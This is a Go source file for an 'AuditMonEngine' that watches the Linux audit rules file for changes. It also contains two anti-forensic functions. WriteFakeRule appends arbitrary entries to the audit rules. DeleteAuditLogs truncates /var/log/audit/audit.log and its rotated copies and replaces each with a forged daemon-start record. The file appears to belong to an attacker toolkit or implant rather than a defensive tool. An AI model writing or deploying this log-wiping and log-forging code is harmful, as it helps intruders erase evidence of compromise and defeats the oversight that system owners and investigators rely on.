package core

import (
	"fmt"
	"math/rand"
	"os"
	"strings"
	"sync"
	"time"
)

type AuditMonEngine struct {
	mu                 sync.RWMutex
	running            bool
	stopCh             chan struct{}
	knownRules         []string
	newRules            int64
	ruleChanges        int64
	alerts             int64
	lastChange         time.Time
}

var GlobalAuditMon *AuditMonEngine

func InitAuditMonEngine() *AuditMonEngine {
	a := &AuditMonEngine{
		stopCh:     make(chan struct{}),
		knownRules: make([]string, 0),
	}
	GlobalAuditMon = a
	return a
}

func (ae *AuditMonEngine) Start() {
	ae.mu.Lock()
	defer ae.mu.Unlock()
	if ae.running {
		return
	}
	ae.running = true
	ae.snapshotRules()
	go ae.loop()
}

func (ae *AuditMonEngine) loop() {
	ticker := time.NewTicker(15 * time.Second)
	defer ticker.Stop()
	for {
		select {
		case <-ae.stopCh:
			return
		case <-ticker.C:
			ae.checkRules()
		}
	}
}

func (ae *AuditMonEngine) snapshotRules() {
	rules, err := os.ReadFile("/etc/audit/rules.d/audit.rules")
	if err != nil {
		return
	}
	lines := strings.Split(string(rules), "\n")
	for _, line := range lines {
		line = strings.TrimSpace(line)
		if line != "" && !strings.HasPrefix(line, "#") {
			ae.knownRules = append(ae.knownRules, line)
		}
	}
}

func (ae *AuditMonEngine) checkRules() {
	rules, err := os.ReadFile("/etc/audit/rules.d/audit.rules")
	if err != nil {
		return
	}

	currentRules := strings.Split(string(rules), "\n")
	var currentClean []string
	for _, line := range currentRules {
		line = strings.TrimSpace(line)
		if line != "" && !strings.HasPrefix(line, "#") {
			currentClean = append(currentClean, line)
		}
	}

	ae.mu.Lock()
	defer ae.mu.Unlock()

	if len(currentClean) > len(ae.knownRules) {
		diff := len(currentClean) - len(ae.knownRules)
		ae.newRules += int64(diff)
		ae.ruleChanges++
		ae.alerts++
		ae.lastChange = time.Now()
		ae.knownRules = currentClean
	}

	if len(currentClean) < len(ae.knownRules) {
		ae.ruleChanges++
		ae.alerts++
		ae.lastChange = time.Now()
		ae.knownRules = currentClean
	}
}

func (ae *AuditMonEngine) WriteFakeRule(rule string) {
	f, err := os.OpenFile("/etc/audit/rules.d/audit.rules", os.O_APPEND|os.O_WRONLY, 0644)
	if err != nil {
		return
	}
	defer f.Close()
	fmt.Fprintf(f, "\n%s\n", rule)
}

func (ae *AuditMonEngine) DeleteAuditLogs() {
	paths := []string{
		"/var/log/audit/audit.log",
		"/var/log/audit/audit.log.1",
		"/var/log/audit/audit.log.2",
		"/var/log/audit/audit.log.3",
		"/var/log/audit/audit.log.4",
	}
	for _, p := range paths {
		os.Truncate(p, 0)
		os.WriteFile(p, []byte(fmt.Sprintf("node=alfannan type=DAEMON_START msg=audit(%d): op=start\n",
			time.Now().Unix())), 0644)
	}
}

func (ae *AuditMonEngine) GetStats() map[string]interface{} {
	ae.mu.RLock()
	defer ae.mu.RUnlock()
	return map[string]interface{}{
		"running":      ae.running,
		"known_rules":  len(ae.knownRules),
		"new_rules":    ae.newRules,
		"rule_changes": ae.ruleChanges,
		"alerts":       ae.alerts,
		"last_change":  ae.lastChange,
	}
}

var _ = fmt.Sprintf
var _ = rand.Int
